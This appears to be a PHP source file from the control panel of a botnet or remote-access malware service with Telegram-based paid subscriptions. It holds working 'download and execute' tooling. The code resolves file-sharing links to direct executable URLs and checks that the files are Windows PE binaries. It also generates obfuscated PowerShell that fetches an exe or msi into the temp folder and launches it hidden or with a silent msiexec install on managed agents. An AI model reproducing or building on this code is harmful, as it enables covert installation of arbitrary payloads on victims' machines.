<?php
// bot. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
function bot_rd_try_load(): bool {
    static $ok = null;
    if ($ok !== null) {
        return $ok;
    }
    $f = CFMD_ROOT . '/lib/bot_rd.php';
    if (!is_file($f)) {
        $ok = false;
        return false;
    }
    require_once $f;
    $ok = function_exists('bot_rd_watch_level');
    return $ok;
}



function bot_subscription_active(PDO $pdo, int $tg_id, bool $isAdmin = false): bool {
    if ($isAdmin || $tg_id <= 0) {
        return true;
    }
    try {
        $st = $pdo->prepare("SELECT 1 FROM bot_subscriptions WHERE tg_id = ? AND expires_at > datetime('now') LIMIT 1");
        $st->execute([$tg_id]);
        return (bool)$st->fetchColumn();
    } catch (Throwable $e) {
        return false;
    }
}



function bot_posix_shell_arg(string $s): string {
    return "'" . str_replace("'", "'\\''", $s) . "'";
}



function bot_request_edge_ips(): array {
    $out = [];
    $peer = bot_normalize_ip(get_direct_remote_addr());
    $raws = [get_direct_remote_addr()];
    if (cfmd_ip_is_cloudflare($peer)) {
        $raws[] = (string)($_SERVER['HTTP_CF_CONNECTING_IP'] ?? '');
        $raws[] = (string)($_SERVER['HTTP_TRUE_CLIENT_IP'] ?? '');
    }
    foreach ($raws as $raw) {
        $ip = bot_normalize_ip((string)$raw);
        if ($ip !== '' && !in_array($ip, $out, true)) {
            $out[] = $ip;
        }
    }
    return $out;
}



/** @return array{url:string,ext:string}|null */
function bot_parse_dex_url(string $raw): ?array {
    $raw = trim($raw);
    if ($raw === '' || strlen($raw) > 1800) {
        return null;
    }
    if (preg_match('/[\s\'"`\r\n\0\\\\]/', $raw)) {
        return null;
    }
    if (!preg_match('#^https?://#i', $raw)) {
        return null;
    }
    $parts = parse_url($raw);
    if (!is_array($parts) || empty($parts['host'])) {
        return null;
    }
    $scheme = strtolower((string)($parts['scheme'] ?? ''));
    if ($scheme !== 'http' && $scheme !== 'https') {
        return null;
    }
    $path = (string)($parts['path'] ?? '');
    $ext = strtolower((string)pathinfo($path, PATHINFO_EXTENSION));
    if ($ext === '' && preg_match('/[?&](?:file|name|filename)=([^&]+)/i', (string)($parts['query'] ?? ''), $qm)) {
        $ext = strtolower((string)pathinfo(urldecode($qm[1]), PATHINFO_EXTENSION));
    }
    if ($ext === 'msi') {
        return ['url' => $raw, 'ext' => 'msi'];
    }
    return ['url' => $raw, 'ext' => 'exe'];
}



function bot_http_get_prefix(string $url, int $limit = 393216, int $redirects = 0, int $timeout = 12): ?string {
    if ($redirects > 3 || !cfmd_public_http_url($url) || $limit < 64) {
        return null;
    }
    $timeout = max(2, min(90, $timeout));
    $ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36';
    if (function_exists('curl_init')) {
        $buf = '';
        $location = '';
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_FOLLOWLOCATION => false,
            CURLOPT_TIMEOUT => $timeout,
            CURLOPT_CONNECTTIMEOUT => min(8, $timeout),
            CURLOPT_USERAGENT => $ua,
            CURLOPT_SSL_VERIFYPEER => true,
            CURLOPT_SSL_VERIFYHOST => 2,
            CURLOPT_HTTPHEADER => ['Accept: */*'],
        ]);
        if (defined('CURLPROTO_HTTP') && defined('CURLPROTO_HTTPS')) {
            curl_setopt($ch, CURLOPT_PROTOCOLS, CURLPROTO_HTTP | CURLPROTO_HTTPS);
            if (defined('CURLOPT_REDIR_PROTOCOLS')) {
                curl_setopt($ch, CURLOPT_REDIR_PROTOCOLS, CURLPROTO_HTTP | CURLPROTO_HTTPS);
            }
        }
        curl_setopt($ch, CURLOPT_HEADERFUNCTION, static function ($ch, $header) use (&$location) {
            if (preg_match('/^Location:\s*(\S+)/i', $header, $m)) {
                $location = trim($m[1]);
            }
            return strlen($header);
        });
        curl_setopt($ch, CURLOPT_WRITEFUNCTION, static function ($ch, $data) use (&$buf, $limit) {
            $buf .= $data;
            return strlen($buf) >= $limit ? 0 : strlen($data);
        });
        curl_exec($ch);
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        if ($code >= 300 && $code < 400 && $location !== '') {
            $next = cfmd_resolve_redirect($url, $location);
            return $next !== '' ? bot_http_get_prefix($next, $limit, $redirects + 1, $timeout) : null;
        }
        return $buf !== '' ? $buf : null;
    }
    $ctx = stream_context_create([
        'http' => [
            'method' => 'GET',
            'header' => "User-Agent: {$ua}\r\nAccept: */*\r\n",
            'timeout' => $timeout,
            'follow_location' => 0,
            'ignore_errors' => true,
        ],
        'ssl' => ['verify_peer' => true, 'verify_peer_name' => true],
    ]);
    $raw = @file_get_contents($url, false, $ctx);
    if (!is_string($raw) || $raw === '') {
        return null;
    }
    return strlen($raw) > $limit ? substr($raw, 0, $limit) : $raw;
}



function bot_bytes_are_pe(string $b): bool {
    if (strlen($b) < 64 || $b[0] !== 'M' || $b[1] !== 'Z') {
        return false;
    }
    $off = unpack('V', substr($b, 0x3C, 4));
    $e = (int)($off[1] ?? 0);
    return $e >= 0x40 && $e + 2 <= strlen($b) && substr($b, $e, 2) === 'PE';
}



function bot_bytes_are_html(string $b): bool {
    $s = ltrim($b);
    return strncasecmp($s, '<!DOCTYPE', 9) === 0
        || strncasecmp($s, '<html', 5) === 0
        || strncasecmp($s, '<head', 5) === 0;
}



function bot_rewrite_share_url(string $url): string {
    if (preg_match('#dropbox\.com/#i', $url)) {
        if (str_contains($url, 'dl=0')) {
            return str_replace('dl=0', 'dl=1', $url);
        }
        if (!str_contains($url, 'dl=')) {
            return $url . (str_contains($url, '?') ? '&' : '?') . 'dl=1';
        }
    }
    if (preg_match('#mediafire\.com/file/[a-zA-Z0-9]+/#i', $url) && !preg_match('#/file/?(\?|#|$)#i', $url)) {
        return rtrim($url, '/') . '/file';
    }
    if (preg_match('#drive\.google\.com/file/d/([^/]+)#i', $url, $m)) {
        return 'https://drive.google.com/uc?export=download&id=' . rawurlencode($m[1]);
    }
    return $url;
}



function bot_html_next_file_url(string $html, string $page): ?string {
    if (preg_match('#https://download\d+\.mediafire\.com/[^"\'\s<>]+#i', $html, $m)) {
        return html_entity_decode($m[0], ENT_QUOTES | ENT_HTML5, 'UTF-8');
    }
    if (preg_match('#(?:href|location)\s*[=:]\s*[\'"](/file/[a-zA-Z0-9]+/[^\'"]+)#i', $html, $m)) {
        return 'https://www.mediafire.com' . html_entity_decode($m[1], ENT_QUOTES | ENT_HTML5, 'UTF-8');
    }
    if (stripos($page, 'dropbox.com') !== false && str_contains($page, 'dl=0')) {
        return str_replace('dl=0', 'dl=1', $page);
    }
    return null;
}



/** Follow share-page HTML to a direct file URL when we can. Never download the full exe on the panel. */
function bot_resolve_dex_url(string $url): array {
    $url = bot_rewrite_share_url($url);
    $seen = [];
    for ($i = 0; $i < 4; $i++) {
        if (isset($seen[$url])) {
            break;
        }
        $seen[$url] = true;
        $body = bot_http_get_prefix($url);
        if ($body === null) {
            return ['url' => $url];
        }
        if (bot_bytes_are_pe($body) || strncmp($body, "\xD0\xCF\x11\xE0", 4) === 0) {
            return ['url' => $url];
        }
        if (!bot_bytes_are_html($body)) {
            return ['url' => $url, 'error' => 'not_pe'];
        }
        $next = bot_html_next_file_url($body, $url);
        if ($next === null || $next === $url) {
            break;
        }
        $url = $next;
    }
    if (preg_match('#mediafire\.com|dropbox\.com|drive\.google\.com#i', $url)) {
        return ['url' => $url];
    }
    return ['url' => $url, 'error' => 'html'];
}



function bot_dex_command(string $url, string $ext, string $mode = 'map'): string {
    $url = str_replace(["'", '"', "\r", "\n", "\0", '`'], '', $url);
    $ext = $ext === 'msi' ? 'msi' : 'exe';
    $mode = $mode === 'run' ? 'run' : 'map';
    if ($mode === 'map' && $ext !== 'msi') {
        return (string)json_encode(['op' => 'smap', 'url' => $url], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    }
    return (string)json_encode(['op' => 'dex', 'url' => $url, 'ext' => $ext, 'mode' => $mode], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
}



function bot_dex_command_ps(string $url, string $ext): string {
    $url = str_replace(["'", '"', "\r", "\n", "\0", '`'], '', $url);
    $ext = $ext === 'msi' ? 'msi' : 'exe';
    $pv = bot_ps_ident();
    $wc = bot_ps_ident();
    $n = bot_ps_ident();
    $out = '[Net.ServicePointManager]::SecurityProtocol=3072;'
        . '$' . $pv . '=Join-Path $env:TEMP ([guid]::NewGuid().Guid+\'.' . $ext . '\');'
        . '$' . $wc . '=New-Object Net.WebClient;'
        . '$' . $wc . '.Headers.Add(\'User-Agent\',\'Mozilla/5.0\');'
        . '1..4|%{$' . $n . '=$_;try{$' . $wc . '.DownloadFile(\'' . $url . '\',$' . $pv . ');break}catch{if($' . $n . '-ge4){throw};Start-Sleep 2}};';
    if ($ext === 'msi') {
        return $out . 'Start-Process msiexec.exe -ArgumentList \'/i\',$' . $pv . ',\'/qn\',\'/norestart\' -WindowStyle Hidden';
    }
    return $out . 'Start-Process $' . $pv . ' -WindowStyle Hidden';
}



function bot_agents_ensure_meta(PDO $pdo): void {
    static $done = false;
    if ($done) {
        return;
    }
    $done = true;
    $flag = CFMD_ROOT . '/storage/.bot_agents_meta';
    if (is_file($flag)) {
        return;
    }
    // Never ALTER from FPM — Duplicate column still takes InnoDB MDL and can lock captcha/stats.
    if (PHP_SAPI !== 'cli') {
        return;
    }
    foreach ([
        "ALTER TABLE bot_agents ADD COLUMN note VARCHAR(240) NOT NULL DEFAULT ''",
        "ALTER TABLE bot_agents ADD COLUMN flag VARCHAR(16) NOT NULL DEFAULT ''",
        "ALTER TABLE bot_agents ADD COLUMN dex_at VARCHAR(32) NOT NULL DEFAULT ''",
    ] as $sql) {
        try {
            $pdo->exec($sql);
        } catch (Throwable $e) {
        }
    }
    if (!is_dir(CFMD_ROOT . '/storage')) {
        @mkdir(CFMD_ROOT . '/storage', 0755, true);
    }
    @file_put_contents($flag, date('c'));
}



function bot_dex_output_ok(string $out, string $cmd = ''): bool {
    if (strpos($out, '"ok":1') !== false || strpos($out, '"ok": 1') !== false) {
        return true;
    }
    $isDex = $cmd !== '' && (strpos($cmd, '"dex"') !== false || strpos($cmd, '"smap"') !== false || stripos($cmd, 'DownloadFile') !== false);
    if (!$isDex) {
        return false;
    }
    $low = strtolower($out);
    return $out === '' || (strlen($out) < 120 && strpos($low, 'error') === false && strpos($low, 'exception') === false);
}



function bot_ip_is_panel_owned(PDO $pdo, string $ip): bool {
    $ip = bot_normalize_ip($ip);
    if ($ip === '' || bot_is_loopback_addr($ip)) {
        return false;
    }
    $server = bot_normalize_ip((string)($_SERVER['SERVER_ADDR'] ?? ''));
    if ($server !== '' && hash_equals($server, $ip)) {
        return true;
    }
    foreach (panel_owned_hosts($pdo) as $h) {
        $hIp = bot_normalize_ip($h);
        if ($hIp !== '' && hash_equals($hIp, $ip)) {
            return true;
        }
        if ($hIp === '' && !bot_is_loopback_host($h)) {
            $res = bot_normalize_ip((string)@gethostbyname($h));
            if ($res !== '' && $res !== $h && hash_equals($res, $ip)) {
                return true;
            }
        }
    }
    return false;
}
